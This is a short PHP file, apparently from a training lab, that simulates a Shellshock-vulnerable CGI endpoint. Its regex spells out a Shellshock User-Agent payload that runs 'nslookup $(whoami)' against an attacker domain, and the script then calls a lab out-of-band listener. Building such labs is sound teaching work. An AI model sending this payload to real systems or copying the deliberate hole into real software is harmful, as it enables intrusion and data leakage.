<?php
header('Content-Type: text/plain; charset=utf-8');
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? '';

/*
 * INTENTIONAL VULNERABILITY: this endpoint emulates a CGI component affected
 * by Shellshock. A function-definition prefix causes the trailing command to run.
 */
if (preg_match('/^\\(\\)\\s*\\{\\s*:\\s*;\\s*\\};\\s*\\/usr\\/bin\\/nslookup\\s+\\$\\(whoami\\)\\.([A-Za-z0-9.-]+)$/', $userAgent, $matches)) {
    $oobValue = 'www-data.' . $matches[1];
    $callback = 'http://lab-01-oob-listener/collect.php?value=' . rawurlencode($oobValue);
    @file_get_contents($callback);
}

echo "Internal analytics service";
